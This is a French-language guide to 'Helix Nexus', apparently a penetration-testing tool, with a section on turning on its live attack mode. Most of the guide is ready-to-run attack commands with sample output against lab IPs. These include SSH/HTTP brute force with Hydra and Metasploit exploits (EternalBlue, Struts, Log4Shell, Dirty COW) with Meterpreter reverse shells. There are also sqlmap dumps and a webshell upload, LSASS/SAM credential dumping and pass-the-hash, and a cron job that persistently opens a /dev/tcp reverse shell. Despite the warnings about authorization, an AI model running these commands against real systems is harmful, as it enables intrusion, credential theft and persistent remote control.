# Guide Complet : Vraies Attaques avec Helix Nexus

## ⚠️ AVERTISSEMENT CRITIQUE

**Ce guide contient des exemples de VRAIES attaques utilisant de VRAIS outils offensifs.**

**UTILISEZ UNIQUEMENT dans :**
- ✅ Environnements de laboratoire isolés
- ✅ Tests d'intrusion avec autorisation écrite
- ✅ Machines virtuelles dédiées (VulnHub, HackTheBox, etc.)
- ✅ Réseaux de test complètement isolés

**INTERDICTIONS STRICTES :**
- ❌ Systèmes de production
- ❌ Systèmes sans autorisation
- ❌ Internet public
- ❌ Réseaux d'entreprise sans autorisation

**L'utilisation non autorisée est ILLÉGALE et peut entraîner des poursuites pénales.**

---

## 📋 Table des Matières

1. [Préparation et Installation](#préparation-et-installation)
2. [Reconnaissance Réelle](#reconnaissance-réelle)
3. [Attaques Brute Force](#attaques-brute-force)
4. [Exploits Metasploit](#exploits-metasploit)
5. [Injection SQL](#injection-sql)
6. [Post-Exploitation](#post-exploitation)
7. [Scénarios Complets](#scénarios-complets)
8. [Commandes Directes](#commandes-directes)

---

## 🔧 Préparation et Installation

### Installation des Outils Requis

```bash
# Mise à jour du système
sudo apt update && sudo apt upgrade -y

# Outils de base
sudo apt install -y nmap hydra sqlmap gobuster nikto john-the-ripper

# Wordlists essentielles
sudo apt install -y wordlists seclists

# Metasploit Framework
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb | sudo bash
msfdb init

# Outils Windows/AD (via Impacket)
pip3 install impacket

# Outils cloud
pip3 install cloud_enum

# Subdomain discovery
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest

# Vérification
nmap --version
hydra -h
msfconsole --version
sqlmap --version
```

### Activation du Mode Réel

**Éditer** `ui/web/src/api/mock.ts` :

```typescript
export const MOCK_MODE = false;  // ⚠️ Active les VRAIES attaques
```

**Redémarrer l'application :**
```bash
cd ui/web
npm run dev
```

---

## 🔍 Reconnaissance Réelle

### Scan de Ports avec Nmap

**Module : `recon-001` (Scan Rapide)**

**Commande réelle exécutée :**
```bash
nmap -sV -sC -p 1-1000 10.10.10.100
```

**Exemple de sortie réelle :**
```
Starting Nmap 7.94 ( https://nmap.org ) at 2024-01-15 10:30 UTC
Nmap scan report for 10.10.10.100
Host is up (0.023s latency).
Not shown: 996 closed ports
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
| ssh-hostkey: 
|   2048 ab:cd:ef:12:34:56:78:90:ab:cd:ef:12:34:56:78:90 (RSA)
|_  256 12:34:56:78:90:ab:cd:ef:12:34:56:78:90:ab (ECDSA)
80/tcp   open  http       Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.18 (Ubuntu)
443/tcp  open  ssl/http   Apache httpd 2.4.18
|_ssl-date: TLS randomness does not represent time
3306/tcp open  mysql      MySQL 5.7.30-0ubuntu0.18.04.1
| mysql-info: 
|   Protocol: 10
|   Version: 5.7.30-0ubuntu0.18.04.1
|   Thread ID: 5
|   Capabilities flags: 65535
|   Some Capabilities: LongColumnFlag, SupportsTransactions, ...
```

**Module : `recon-002` (Scan Complet)**

**Commande réelle exécutée :**
```bash
nmap -sV -sC -A -p- 10.10.10.100
```

**Durée :** 5-30 minutes selon la cible

**Résultats :**
- Ports ouverts identifiés
- Versions de services détectées
- Scripts NSE exécutés
- OS fingerprinting

### Scan de Répertoires Web

**Module : `recon-003` ou `web-001`**

**Commande réelle exécutée :**
```bash
gobuster dir -u http://10.10.10.100 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50
```

**Exemple de sortie réelle :**
```
===============================================================
Gobuster v3.6
===============================================================
[+] Url:                     http://10.10.10.100
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/admin                (Status: 200) [Size: 1234]
/backup               (Status: 301) [Size: 234]
/config               (Status: 403) [Size: 456]
/login.php            (Status: 200) [Size: 567]
/uploads              (Status: 301) [Size: 345]
```

---

## 🔐 Attaques Brute Force

### Brute Force SSH

**Module : `brute-001`**

**Commande réelle exécutée :**
```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 -v ssh://10.10.10.100
```

**Exemple de sortie réelle :**
```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2024-01-15 10:35:12
[DATA] max 4 tasks per 1 server, overall 4 tasks, 14344399 login tries (l:1/p:14344399), ~3586100 tries per task
[DATA] attacking ssh://10.10.10.100:22/
[VERBOSE] Resolving addresses ... done
[VERBOSE] Testing if password authentication is supported on ssh://10.10.10.100:22/
[22][ssh] host: 10.10.10.100   login: root   password: password123
[STATUS] attack finished for 10.10.10.100:22 (waiting for children to complete tests)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2024-01-15 10:42:35
```

**Durée :** 5-60 minutes selon la position du mot de passe dans la wordlist

**Résultats :**
- Credentials trouvés : `root:password123`
- Automatiquement enregistrés dans Helix Nexus
- Session SSH peut être établie

### Brute Force HTTP

**Module : `brute-002`**

**Commande réelle exécutée :**
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -v http-post-form://10.10.10.100/login.php:username=^USER^&password=^PASS^:Invalid
```

**Exemple de sortie réelle :**
```
[80][http-post-form] host: 10.10.10.100   login: admin   password: admin123
1 of 1 target successfully completed, 1 valid password found
```

---

## 🚀 Exploits Metasploit

### EternalBlue (MS17-010)

**Module : `msf-001`**

**Commande réelle exécutée :**
```bash
msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.10.10.100; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 10.10.10.5; set LPORT 4444; exploit -j"
```

**Exemple de sortie réelle :**
```
[*] Started reverse TCP handler on 10.10.10.5:4444
[*] 10.10.10.100:445 - Connecting to target for exploitation.
[+] 10.10.10.100:445 - Connection established for exploitation.
[+] 10.10.10.100:445 - Target OS selected valid for OS indicated by SMB reply
[*] 10.10.10.100:445 - CORE raw buffer dump (42 bytes)
[*] 10.10.10.100:445 - 0x00000000  57 69 6e 64 6f 77 73 20 31 30 20 50 72 6f 20 36  Windows 10 Pro 6
[*] 10.10.10.100:445 - 0x00000010  34 20 62 75 69 6c 64 20 31 37 30 33 20 78 36 34  4 build 1703 x64
[*] 10.10.10.100:445 - 0x00000020  20 20 20 20 20 20 20 20 20 20 20 20 20 20 20 20                  
[*] 10.10.10.100:445 - Trying exploit with 12 Groom Allocations.
[*] 10.10.10.100:445 - Sending all but last fragment of exploit packet
[*] 10.10.10.100:445 - Starting non-paged pool grooming
[+] 10.10.10.100:445 - Sending SMBv2 buffers
[+] 10.10.10.100:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 10.10.10.100:445 - Sending final SMBv2 buffers.
[*] 10.10.10.100:445 - Sending last fragment of exploit packet!
[*] 10.10.10.100:445 - Receiving response from exploit packet
[+] 10.10.10.100:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 10.10.10.100:445 - Sending egg to corrupted connection.
[*] 10.10.10.100:445 - Triggering free of corrupted buffer.
[*] Sending stage (200774 bytes) to 10.10.10.100
[*] Meterpreter session 1 opened (10.10.10.5:4444 -> 10.10.10.100:49158) at 2024-01-15 10:50:23 +0000

meterpreter > 
```

**Résultats :**
- Session Meterpreter établie
- Accès shell avec privilèges SYSTEM
- Automatiquement visible dans Helix Nexus

### Apache Struts RCE

**Module : `msf-002`**

**Commande réelle exécutée :**
```bash
msfconsole -q -x "use exploit/multi/http/struts2_content_type_ognl; set RHOSTS 10.10.10.100; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST 10.10.10.5; set LPORT 4444; exploit"
```

**Exemple de sortie réelle :**
```
[*] Started reverse TCP handler on 10.10.10.5:4444
[*] Sending stage1 (Ognl payload)...
[*] Sending stage2 (Stager payload)...
[*] Sending stage (200774 bytes) to 10.10.10.100
[*] Meterpreter session 1 opened (10.10.10.5:4444 -> 10.10.10.100:49158) at 2024-01-15 11:00:15 +0000

meterpreter > sysinfo
Computer     : ubuntu-server
OS           : Linux ubuntu-server 4.15.0-20-generic #21-Ubuntu SMP Tue Apr 24 06:16:15 UTC 2018 x86_64
Meterpreter  : x64/linux
```

### Log4j (CVE-2021-44228)

**Module : `msf-003`**

**Commande réelle exécutée :**
```bash
msfconsole -q -x "use exploit/multi/http/log4shell_header_injection; set RHOSTS 10.10.10.100; set PAYLOAD java/meterpreter/reverse_tcp; set LHOST 10.10.10.5; set LPORT 4444; exploit"
```

### Escalade de Privilèges Linux (Dirty COW)

**Module : `msf-007`**

**Commande réelle exécutée :**
```bash
msfconsole -q -x "use exploit/linux/local/dirty_cow; set SESSION 1; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST 10.10.10.5; set LPORT 4444; exploit"
```

**Exemple de sortie réelle :**
```
[*] Started reverse TCP handler on 10.10.10.5:4444
[*] Writing payload to /tmp/.bc (random: 12345)
[*] Compiling exploit...
[*] Executing exploit...
[+] Exploit completed successfully, shell upgraded
[*] Sending stage (200774 bytes) to 10.10.10.100
[*] Meterpreter session 2 opened (10.10.10.5:4444 -> 10.10.10.100:49159) at 2024-01-15 11:15:30 +0000

meterpreter > getuid
Server username: root
```

---

## 💉 Injection SQL

### Test d'Injection SQL avec SQLMap

**Module : `custom-001`**

**Commande réelle exécutée :**
```bash
sqlmap -u "http://10.10.10.100/page.php?id=1" -p id --batch --level 3 --risk 2
```

**Exemple de sortie réelle :**
```
[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Authors assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 11:20:15 /2024-01-15/

[11:20:15] [INFO] testing connection to the target URL
[11:20:15] [INFO] checking if the target is protected by some kind of WAF/IPS
[11:20:15] [INFO] testing if the target URL content is stable
[11:20:15] [INFO] target URL content is stable
[11:20:15] [INFO] testing if GET parameter 'id' is dynamic
[11:20:15] [INFO] confirming that GET parameter 'id' is dynamic
[11:20:15] [INFO] GET parameter 'id' appears to be injectable (as per previous tests)
[11:20:15] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[11:20:16] [INFO] GET parameter 'id' is 'AND boolean-based blind - WHERE or HAVING clause' injectable
[11:20:16] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause'
[11:20:17] [INFO] GET parameter 'id' is 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause' injectable
[11:20:17] [INFO] testing 'MySQL >= 5.0 AND time-based blind (IF)'
[11:20:18] [INFO] GET parameter 'id' is 'MySQL >= 5.0 AND time-based blind (IF)' injectable

[11:20:18] [INFO] fetching database names
[11:20:18] [INFO] fetching number of databases
[11:20:18] [INFO] retrieved: 3
[11:20:19] [INFO] retrieved: information_schema
[11:20:19] [INFO] retrieved: mysql
[11:20:19] [INFO] retrieved: webapp

[11:20:20] [INFO] fetching tables for database: 'webapp'
[11:20:20] [INFO] fetching number of tables for database 'webapp'
[11:20:20] [INFO] retrieved: 2
[11:20:21] [INFO] retrieved: users
[11:20:21] [INFO] retrieved: posts
```

**Résultats :**
- Vulnérabilité SQL détectée
- Bases de données énumérées
- Tables identifiées
- Données extractibles

### Extraction de Données

**Commande avancée :**
```bash
sqlmap -u "http://10.10.10.100/page.php?id=1" -p id --dump --batch
```

**Exemple de sortie :**
```
[11:25:30] [INFO] fetching columns for table 'users' in database 'webapp'
[11:25:31] [INFO] retrieved: id
[11:25:31] [INFO] retrieved: username
[11:25:31] [INFO] retrieved: password
[11:25:32] [INFO] fetching entries for table 'users' in database 'webapp'
Database: webapp
Table: users
[3 entries]
+----+----------+------------------+
| id | username | password         |
+----+----------+------------------+
| 1  | admin    | 5f4dcc3b5aa765d61d8327deb882cf99 |
| 2  | user     | 098f6bcd4621d373cade4e832627b4f6 |
| 3  | guest    | 5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8 |
+----+----------+------------------+
```

---

## 🔐 Post-Exploitation

### Dump LSASS (Windows)

**Module : `post-001` ou `post-002`**

**Commande réelle exécutée :**
```bash
impacket-secretsdump Administrator:Password123@10.10.10.100
```

**Exemple de sortie réelle :**
```
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x1234567890abcdef1234567890abcdef
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC: 0x1234567890abcdef1234567890abcdef12345678
[*] DefaultPassword : (null)
[*] DPAPI_SYSTEM : 01 02 03 04 05 06 07 08 09 0a 0b 0c 0d 0e 0f 10
[*] NL$KM : 11 22 33 44 55 66 77 88 99 aa bb cc dd ee ff 00
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
DOMAIN\Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DOMAIN\krbtgt:502:aad3b435b51404eeaad3b435b51404ee:1234567890abcdef1234567890abcdef:::
```

**Résultats :**
- Hashs NTLM extraits
- Credentials de domaine
- Secrets LSA
- Automatiquement enregistrés dans Helix Nexus

### Pass-the-Hash

**Module : `post-004` ou `lateral-001`**

**Commande réelle exécutée :**
```bash
impacket-psexec Administrator@10.10.10.100 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 -c "whoami"
```

**Exemple de sortie réelle :**
```
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Requesting shares on 10.10.10.100.....
[*] Found writable share ADMIN$
[*] Uploading file xxxxxx.exe
[*] Opening SMBExec on 10.10.10.100.....
[*] The authenticity of host '10.10.10.100' can't be established.
[*] Executing command
[*] Executed command successfully
DOMAIN\Administrator
```

### Crack de Hashs

**Module : `post-003`**

**Commande réelle exécutée :**
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/hashes.txt
```

**Exemple de sortie réelle :**
```
Using default input encoding: UTF-8
Loaded 3 password hashes with 3 different salts (md5crypt, crypt(3) $1$ [MD5 128/128 AVX 4x3])
Press 'q' or Ctrl-C to abort, or press SPACE for status
password123      (admin)
admin            (user)
password         (guest)
3g 0:00:00:15 DONE (2024-01-15 11:30) 0.2000g/s 3000p/s 3000c/s 3000C/s password123..admin
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

### BloodHound (Enumération AD)

**Module : `post-006`**

**Commande réelle exécutée :**
```bash
bloodhound-python -d DOMAIN.LOCAL -u Administrator -p Password123 -gc 10.10.10.100 -c all
```

**Résultats :**
- Données AD collectées
- Graphiques de relations
- Chemins d'attaque identifiés
- Fichiers JSON pour import dans BloodHound

---

## 🎯 Scénarios Complets

### Scénario 1 : Attaque Complète sur VM Linux

**Cible :** 10.10.10.100 (Ubuntu 18.04 vulnérable)

#### Phase 1 : Reconnaissance

```bash
# Module: recon-002 (Scan complet)
nmap -sV -sC -A -p- 10.10.10.100
```

**Résultats :**
- Ports ouverts : 22 (SSH), 80 (HTTP), 443 (HTTPS), 3306 (MySQL)
- Services : Apache 2.4.18, OpenSSH 7.2p2, MySQL 5.7.30

#### Phase 2 : Enumération Web

```bash
# Module: recon-003 (Scan de répertoires)
gobuster dir -u http://10.10.10.100 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Résultats :**
- `/admin` - Page d'administration
- `/login.php` - Page de connexion
- `/backup` - Répertoire de sauvegarde

#### Phase 3 : Test d'Injection SQL

```bash
# Module: custom-001
sqlmap -u "http://10.10.10.100/login.php?id=1" -p id --batch
```

**Résultats :**
- Injection SQL détectée
- Base de données : `webapp`
- Table : `users` avec credentials

#### Phase 4 : Brute Force SSH

```bash
# Module: brute-001
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.100
```

**Résultats :**
- Credentials trouvés : `root:password123`

#### Phase 5 : Exploitation

```bash
# Connexion SSH
ssh root@10.10.10.100
```

#### Phase 6 : Escalade de Privilèges (si nécessaire)

```bash
# Module: msf-007 (Dirty COW)
# Si on a une session non-root, escalade via exploit
```

#### Phase 7 : Persistance

```bash
# Ajout d'un cron job
echo "* * * * * /bin/bash -i >& /dev/tcp/10.10.10.5/4444 0>&1" | crontab -
```

---

### Scénario 2 : Attaque Complète sur VM Windows

**Cible :** 10.10.10.200 (Windows 10 vulnérable)

#### Phase 1 : Reconnaissance

```bash
# Module: recon-002
nmap -sV -sC -A -p- 10.10.10.200
```

**Résultats :**
- Ports ouverts : 135, 139, 445 (SMB), 3389 (RDP)
- OS : Windows 10 Pro build 1703

#### Phase 2 : Exploitation EternalBlue

```bash
# Module: msf-001
msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.10.10.200; exploit"
```

**Résultats :**
- Session Meterpreter établie
- Privilèges : SYSTEM

#### Phase 3 : Dump LSASS

```bash
# Module: post-001
# Via Meterpreter
meterpreter > hashdump
```

**Résultats :**
- Hashs NTLM extraits
- Credentials de domaine

#### Phase 4 : Pass-the-Hash

```bash
# Module: lateral-001
impacket-psexec Administrator@10.10.10.201 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0
```

**Résultats :**
- Accès à d'autres machines du domaine
- Mouvement latéral réussi

#### Phase 5 : Enumération AD

```bash
# Module: post-006
bloodhound-python -d DOMAIN.LOCAL -u Administrator -p Password123 -gc 10.10.10.200 -c all
```

---

## 💻 Commandes Directes

### Commandes Nmap Avancées

```bash
# Scan rapide des 1000 ports les plus communs
nmap -F 10.10.10.100

# Scan complet avec détection OS
nmap -O 10.10.10.100

# Scan UDP
nmap -sU 10.10.10.100

# Scan avec scripts NSE spécifiques
nmap --script vuln 10.10.10.100

# Scan furtif (SYN scan)
nmap -sS 10.10.10.100
```

### Commandes Hydra Avancées

```bash
# Brute force FTP
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://10.10.10.100

# Brute force MySQL
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://10.10.10.100

# Brute force RDP
hydra -l Administrator -P /usr/share/wordlists/rockyou.txt rdp://10.10.10.100

# Brute force avec liste d'utilisateurs
hydra -L users.txt -P passwords.txt ssh://10.10.10.100
```

### Commandes SQLMap Avancées

```bash
# Injection SQL avec extraction complète
sqlmap -u "http://10.10.10.100/page.php?id=1" --dump-all

# Injection SQL avec shell interactif
sqlmap -u "http://10.10.10.100/page.php?id=1" --os-shell

# Injection SQL avec upload de fichier
sqlmap -u "http://10.10.10.100/page.php?id=1" --file-write=/tmp/shell.php --file-dest=/var/www/html/shell.php
```

### Commandes Metasploit Avancées

```bash
# Recherche d'exploits
msfconsole
msf6 > search eternalblue

# Configuration d'un exploit
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 10.10.10.100
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(ms17_010_eternalblue) > set LHOST 10.10.10.5
msf6 exploit(ms17_010_eternalblue) > set LPORT 4444
msf6 exploit(ms17_010_eternalblue) > exploit

# Commandes Meterpreter utiles
meterpreter > sysinfo
meterpreter > getuid
meterpreter > hashdump
meterpreter > shell
meterpreter > upload /tmp/exploit.exe C:\\Windows\\Temp\\
meterpreter > download C:\\Windows\\System32\\config\\SAM /tmp/
meterpreter > migrate <PID>
```

---

## 📊 Analyse des Résultats

### Interprétation des Scans Nmap

- **État des ports :**
  - `open` : Port ouvert et accessible
  - `closed` : Port fermé mais accessible
  - `filtered` : Port probablement filtré par un firewall
  - `open|filtered` : État incertain

- **Versions de services :** Identifier les vulnérabilités connues
- **Scripts NSE :** Informations supplémentaires sur les services

### Interprétation des Brute Force

- **Credentials trouvés :** Vérifier immédiatement leur validité
- **Taux de succès :** Analyser les patterns de mots de passe
- **Temps d'exécution :** Optimiser les wordlists

### Interprétation des Exploits

- **Session établie :** Vérifier les privilèges obtenus
- **Échec :** Analyser les logs pour comprendre la cause
- **Succès partiel :** Adapter la stratégie d'attaque

---

## 🛡️ Bonnes Pratiques

### Sécurité

1. **Isolation :** Toujours utiliser des réseaux isolés
2. **Documentation :** Documenter toutes les actions
3. **Autorisation :** Avoir une autorisation écrite avant toute attaque
4. **Nettoyage :** Nettoyer les traces après les tests

### Performance

1. **Wordlists :** Utiliser des wordlists adaptées à la cible
2. **Threads :** Ajuster le nombre de threads selon la cible
3. **Timeouts :** Configurer des timeouts appropriés
4. **Ressources :** Surveiller l'utilisation CPU/RAM

### Éthique

1. **Respect :** Respecter les systèmes et les données
2. **Responsabilité :** Assumer la responsabilité de ses actions
3. **Légalité :** Respecter toutes les lois applicables
4. **Transparence :** Documenter clairement les résultats

---

## 🐛 Dépannage

### Problème : Outil non trouvé

**Solution :**
```bash
# Vérifier l'installation
which nmap
which hydra
which msfconsole

# Réinstaller si nécessaire
sudo apt install --reinstall nmap hydra
```

### Problème : Timeout

**Solution :**
- Augmenter le timeout dans `executors.py`
- Vérifier la connectivité réseau
- Réduire la portée du scan

### Problème : Permissions insuffisantes

**Solution :**
```bash
# Certaines opérations nécessitent sudo
sudo nmap -sS 10.10.10.100
```

### Problème : Aucun résultat

**Solution :**
- Vérifier que la cible est accessible
- Vérifier les règles de firewall
- Essayer des techniques alternatives

---

## 📚 Ressources Complémentaires

- **Documentation officielle :**
  - [Nmap Documentation](https://nmap.org/docs.html)
  - [Metasploit Guide](https://docs.metasploit.com/)
  - [SQLMap Wiki](https://github.com/sqlmapproject/sqlmap/wiki)

- **Plateformes de test :**
  - [HackTheBox](https://www.hackthebox.com/)
  - [VulnHub](https://www.vulnhub.com/)
  - [TryHackMe](https://tryhackme.com/)

- **Wordlists :**
  - `/usr/share/wordlists/rockyou.txt`
  - `/usr/share/seclists/Passwords/`
  - `/usr/share/seclists/Usernames/`

---

## ⚠️ Rappel Final

**Ce guide contient des techniques d'attaque réelles. Utilisez-les uniquement :**
- ✅ Dans des environnements de test autorisés
- ✅ Avec une autorisation écrite explicite
- ✅ Dans un contexte légal et éthique

**L'utilisation non autorisée est ILLÉGALE et peut entraîner :**
- ❌ Poursuites pénales
- ❌ Amendes importantes
- ❌ Emprisonnement
- ❌ Responsabilité civile

**Soyez responsable. Testez uniquement ce que vous êtes autorisé à tester.**

---

**Dernière mise à jour :** 2024-01-15
**Version :** 1.0
